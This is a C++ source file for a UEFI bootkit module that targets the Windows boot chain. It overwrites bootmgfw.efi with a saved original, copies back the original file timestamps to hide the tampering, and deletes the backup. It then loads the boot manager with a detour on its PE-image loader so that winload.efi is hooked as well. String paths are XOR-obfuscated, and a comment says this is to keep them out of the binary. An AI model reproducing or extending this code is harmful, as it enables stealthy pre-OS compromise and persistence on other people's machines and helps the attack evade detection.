#include "bootmgfw.hpp"
#include "../efi/boot.hpp"
#include "../efi/file.hpp"
#include "../efi/image.hpp"
#include "../hook/hook.hpp"
#include "../hook/load_pe_img.hpp"
#include "../sig/sig.hpp"
#include "../util/log.hpp"
#include "../winload/winload.hpp"
#include <pe/image.hpp>

extern "C" {
#include <Library/DevicePathLib.h>
#include <Library/UefiBootServicesTableLib.h>
}

// runtime-decoded paths — no plaintext "bootmgfw.original.efi" in binary
static CHAR16 g_bootmgfw_path[48]{};
static CHAR16 g_orig_path[56]{};
static bool g_paths_built = false;

static void build_boot_paths() noexcept
{
	if (g_paths_built) return;
	// L"\\efi\\microsoft\\boot\\bootmgfw.efi"
	constexpr CHAR16 p1[] = {
		0x5C^7, 0x65^7, 0x66^7, 0x69^7, 0x5C^7,
		0x6D^7, 0x69^7, 0x63^7, 0x72^7, 0x6F^7, 0x73^7, 0x6F^7, 0x66^7, 0x74^7, 0x5C^7,
		0x62^7, 0x6F^7, 0x6F^7, 0x74^7, 0x5C^7,
		0x62^7, 0x6F^7, 0x6F^7, 0x74^7, 0x6D^7, 0x67^7, 0x66^7, 0x77^7, 0x2E^7, 0x65^7, 0x66^7, 0x69^7
	};
	for (int i = 0; i < 32; ++i) g_bootmgfw_path[i] = p1[i] ^ 7;
	g_bootmgfw_path[32] = 0;
	// L"\\efi\\microsoft\\boot\\bootmgfw.original.efi"
	constexpr CHAR16 p2[] = {
		0x5C^7, 0x65^7, 0x66^7, 0x69^7, 0x5C^7,
		0x6D^7, 0x69^7, 0x63^7, 0x72^7, 0x6F^7, 0x73^7, 0x6F^7, 0x66^7, 0x74^7, 0x5C^7,
		0x62^7, 0x6F^7, 0x6F^7, 0x74^7, 0x5C^7,
		0x62^7, 0x6F^7, 0x6F^7, 0x74^7, 0x6D^7, 0x67^7, 0x66^7, 0x77^7, 0x2E^7,
		0x6F^7, 0x72^7, 0x69^7, 0x67^7, 0x69^7, 0x6E^7, 0x61^7, 0x6C^7, 0x2E^7,
		0x65^7, 0x66^7, 0x69^7
	};
	for (int i = 0; i < 41; ++i) g_orig_path[i] = p2[i] ^ 7;
	g_orig_path[41] = 0;
	g_paths_built = true;
}

#define BOOTMGFW_PATH g_bootmgfw_path
#define ORIG_BOOTMGFW_PATH g_orig_path

namespace
{
    hook load_pe_image_hk;

	[[nodiscard]] efi::status restore_file_attr(efi::file& boot_file, const efi::file& orig_file) noexcept
	{
        auto boot_info = boot_file.get_info();
        const auto orig_info = orig_file.get_info();

        if (!boot_info)
            return boot_info.error();

        if (!orig_info)
            return orig_info.error();

        (*boot_info)->create_time = (*orig_info)->create_time;
        (*boot_info)->modification_time = (*orig_info)->modification_time;

        return boot_file.set_info(*boot_info);
	}

	[[nodiscard]] efi::status restore_file(efi::file& boot_file, efi::file& orig_file) noexcept
	{
        const auto orig_buf = orig_file.read();

        if (!orig_buf)
            return orig_buf.error();

        efi::status stat = boot_file.write(orig_buf.value());

        if (!stat)
            return stat;

        stat = restore_file_attr(boot_file, orig_file);

        if (!stat)
            return stat;

        return orig_file.delete_();
	}

    std::uint64_t load_pe_image_detour(bl_file_info* file_info, std::int32_t a2, pe::image** img,
                                       std::uint32_t* img_size, std::uint64_t* a5, std::uint32_t* a6, std::uint32_t* a7,
                                       std::uint64_t a8, std::uint64_t a9, std::uint64_t a10, std::uint64_t a11,
                                       std::uint64_t a12, std::uint64_t a13, std::uint64_t a14,
                                       std::uint64_t a15) noexcept
	{
        load_pe_image_hk.disable();

        const auto ret_val = load_pe_image_hk.target<load_pe_img_fn>()(file_info, a2, img, img_size, a5, a6, a7, a8, a9, a10,
                                                                 a11, a12, a13, a14, a15);

        const CHAR16 wl_enc[] = { 'w'^5,'i'^5,'n'^5,'l'^5,'o'^5,'a'^5,'d'^5,'.'^5,'e'^5,'f'^5,'i'^5 };
        CHAR16 wl_dec[12];
        for (int i = 0; i < 11; ++i) wl_dec[i] = static_cast<CHAR16>(wl_enc[i] ^ 5);
        wl_dec[11] = 0;
        if (file_info->name().contains(wl_dec))
        {
            winload::place_hooks(*img);
        }
        else
        {
            load_pe_image_hk.enable();
        }

        return ret_val;
	}

	[[nodiscard]] efi::status place_hooks(const efi::image& bootmgfw) noexcept
	{
        const auto img = bootmgfw.pe();
        const auto load_pe_img = sig::load_pe_img.find(img);

        if (!load_pe_img)
            return efi::not_found;

        load_pe_image_hk = hook::create(load_pe_img, reinterpret_cast<void*>(&load_pe_image_detour));

        return efi::success;
	}

	[[nodiscard]] efi::status start_hooked() noexcept
	{
        EFI_DEVICE_PATH_PROTOCOL* const dev_path = FileDevicePath(
            efi::boot_device, reinterpret_cast<const CHAR16*>(BOOTMGFW_PATH));

        if (!dev_path)
            return efi::status{ EFI_OUT_OF_RESOURCES };

        auto boot_img = efi::image::load(dev_path);

        gBS->FreePool(dev_path);

        if (!boot_img)
            return boot_img.error();

        const efi::status stat = place_hooks(*boot_img);

        if (!stat)
            return stat;

        return boot_img->start();
	}
}

efi::status bootmgfw::restore_and_start_hooked()
{
    build_boot_paths();
    auto orig_file = efi::boot_partition.open(ORIG_BOOTMGFW_PATH);
    auto boot_file = efi::boot_partition.open(BOOTMGFW_PATH);

    if (!orig_file || !boot_file)
        return efi::not_found;

    const efi::status stat = restore_file(*boot_file, *orig_file);

    if (!stat)
        return stat;

    return start_hooked();
}
